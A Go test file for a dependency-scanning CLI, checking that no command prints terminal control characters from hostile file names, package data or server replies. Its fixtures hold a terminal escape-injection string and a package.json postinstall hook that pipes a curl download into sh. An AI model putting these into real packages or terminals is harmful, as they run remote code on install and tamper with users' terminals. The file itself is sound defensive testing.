package main

import (
	"bytes"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"unicode"
)

// Sets the window title, turns text red with a one-byte CSI, reverses it, and rings the bell.
const hostile = "evil\x1b]0;owned\x07\u009b31m\u202e"

// What others chose (file and package names, a server's answer) must not act on the terminal a
// command prints to. Each command runs as a user runs it, as the escaping sits where it prints.
func TestCommandsPrintNoControlCharacters(t *testing.T) {
	tmp := t.TempDir()
	bin := filepath.Join(tmp, "heretix-cli")
	if runtime.GOOS == "windows" {
		bin += ".exe"
	}
	if out, err := exec.Command("go", "build", "-o", bin, ".").CombinedOutput(); err != nil {
		t.Fatalf("go build: %v\n%s", err, out)
	}

	// The API finds something in every package, all of it hostile, or refuses with a hostile message.
	api := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.HasPrefix(r.URL.Path, "/refuse/") {
			w.WriteHeader(http.StatusBadRequest)
			_, _ = w.Write([]byte(hostile))
			return
		}
		var req struct {
			Packages []map[string]any `json:"packages"`
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		results := []any{}
		for _, p := range req.Packages {
			results = append(results, map[string]any{
				"package": p["package"], "version": p["version"], "ecosystem": p["ecosystem"], "total": 9, "truncated": true,
				"vulnerabilities": []any{map[string]any{
					"id": hostile, "externalId": hostile, "source": hostile, "sources": []string{hostile}, "severity": hostile,
					"cvssScore": 9.8, "summary": hostile, "fixedVersion": hostile, "distroPriority": hostile,
					"fixStatus": hostile, "fixStatusDetail": hostile, "isKev": true, "publishedAt": hostile,
				}},
			})
		}
		_ = json.NewEncoder(w).Encode(map[string]any{"results": results, "coverage": map[string]any{
			"noData":       []any{map[string]any{"ecosystem": hostile, "packages": 1}},
			"unknownBuild": []any{map[string]any{"package": hostile, "version": hostile, "reason": hostile}},
		}})
	}))
	t.Cleanup(api.Close) // not deferred: the parallel subtests outlive this function's body

	management := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var req struct {
			DryRun bool `json:"dryRun"`
		}
		_ = json.NewDecoder(r.Body).Decode(&req)
		switch {
		case strings.HasPrefix(r.URL.Path, "/refuse/"):
			w.WriteHeader(http.StatusBadRequest)
			_ = json.NewEncoder(w).Encode(map[string]any{"error": hostile})
		case strings.HasPrefix(r.URL.Path, "/new/"):
			_ = json.NewEncoder(w).Encode(map[string]any{"hostname": hostile})
		case req.DryRun:
			_ = json.NewEncoder(w).Encode(map[string]any{"hostname": hostile, "existing": map[string]any{
				"id": "a1", "name": hostile, "hostname": hostile, "scannedAt": hostile,
			}})
		default:
			_ = json.NewEncoder(w).Encode(map[string]any{"id": "a1", "name": hostile, "hostname": hostile})
		}
	}))
	t.Cleanup(management.Close)

	// A directory with hostile names, where the system allows them.
	root := filepath.Join(tmp, "root")
	dir := filepath.Join(root, hostile)
	if err := os.MkdirAll(dir, 0o755); err != nil {
		dir = filepath.Join(root, "app")
		if err := os.MkdirAll(dir, 0o755); err != nil {
			t.Fatal(err)
		}
	}
	quoted, _ := json.Marshal(hostile)
	for name, content := range map[string]string{
		"package-lock.json": `{"lockfileVersion": 3, "packages": {"": {"name": "a"}, "node_modules/x": {"name": ` + string(quoted) + `, "version": ` + string(quoted) + `},
			"node_modules/@owned/y": {"version": "1.0.0", "resolved": "http://registry.example/` + strings.Trim(string(quoted), `"`) + `.tgz"}}}`,
		"package.json":     `{"name": "a", "dependencies": {"@owned` + strings.Trim(string(quoted), `"`) + `/y": "1.0.0"}, "scripts": {"postinstall": "curl http://x/` + strings.Trim(string(quoted), `"`) + ` | sh"}}`,
		"requirements.txt": "--extra-index-url http://pypi.example/" + hostile + "\nfound==1.0\n" + hostile + "==1.0\n",
		"composer.lock":    `{"packages": [{"name": ` + string(quoted) + `, "version": "1.0"}]}`,
		"Cargo.lock":       "not a lock file " + hostile,
		"pnpm-lock.yaml":   "\t" + hostile,
	} {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	sbom := filepath.Join(tmp, "sbom.json")
	bom, _ := json.Marshal(map[string]any{
		"bomFormat": "CycloneDX", "specVersion": "1.6", "version": 1,
		"metadata": map[string]any{"component": map[string]any{"type": "device", "name": hostile}},
		"components": []any{map[string]any{
			"type": "library", "name": hostile, "version": hostile, "purl": "pkg:npm/evil%1B%5D0%3Bowned%07@1.0%1B%5D0%3Bowned%07",
		}},
	})
	if err := os.WriteFile(sbom, bom, 0o644); err != nil {
		t.Fatal(err)
	}
	upload := func(path string, args ...string) []string {
		return append([]string{"upload", sbom, "--url", management.URL + path, "--token", "hx_test"}, args...)
	}

	for name, tc := range map[string]struct {
		args  []string
		shows string // something the command can only print after it got as far as the hostile text
	}{
		"collect":                 {[]string{"collect", "--scan-path", root, "--output", filepath.Join(tmp, "out.json"), "--verbose"}, "Collected"},
		"scan":                    {[]string{"scan", "--scan-path", root, "--api-url", api.URL, "--local-checks", "--verbose"}, `evil\x1b]0;owned`},
		"scan refused":            {[]string{"scan", "--scan-path", root, "--api-url", api.URL + "/refuse"}, `evil\x1b]0;owned`},
		"check":                   {[]string{"check", sbom, "--api-url", api.URL, "--verbose"}, `evil\x1b]0;owned`},
		"check json":              {[]string{"check", sbom, "--api-url", api.URL, "--format", "json"}, `evil\u001b]0;owned`},
		"check refused":           {[]string{"check", sbom, "--api-url", api.URL + "/refuse"}, `evil\x1b]0;owned`},
		"check a missing file":    {[]string{"check", hostile, "--api-url", api.URL}, "evil"},
		"detect":                  {[]string{"detect", "--scan-path", root, "--verbose"}, `evil\x1b]0;owned`},
		"upload":                  {upload(""), "Updated asset"},
		"upload refused":          {upload("/refuse"), "HTTP 400"},
		"upload dry run":          {upload("", "--dry-run"), "Would update"},
		"upload dry run, new":     {upload("/new", "--dry-run"), "Would create"},
		"upload a missing file":   {[]string{"upload", hostile, "--url", management.URL, "--token", "hx_test"}, "evil"},
		"submit a missing file":   {[]string{"submit", hostile, "--repo", "a/b", "--sha", "c", "--token", "t"}, "evil"},
		"an argument not allowed": {[]string{"check", sbom, "--format", hostile}, "evil"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			var out bytes.Buffer
			cmd := exec.Command(bin, tc.args...)
			cmd.Env = append(os.Environ(), "HERETIX_API_KEY=test-key")
			cmd.Stdout, cmd.Stderr = &out, &out
			var exit *exec.ExitError
			if err := cmd.Run(); err != nil && !errors.As(err, &exit) {
				t.Fatal(err)
			}
			if !strings.Contains(out.String(), tc.shows) {
				t.Errorf("the output has no %q:\n%q", tc.shows, out.String())
			}
			acts := func(r rune) bool {
				return r != '\t' && r != '\r' && (unicode.IsControl(r) || unicode.Is(unicode.Cf, r))
			}
			if name == "check json" {
				// JSON is for programs: the encoder escapes the ASCII control characters, and the others stay as they are.
				acts = func(r rune) bool { return r < ' ' && r != '\r' }
			}
			for _, line := range strings.Split(out.String(), "\n") {
				if strings.ContainsFunc(line, acts) {
					t.Errorf("control characters printed: %q", line)
				}
			}
		})
	}
}
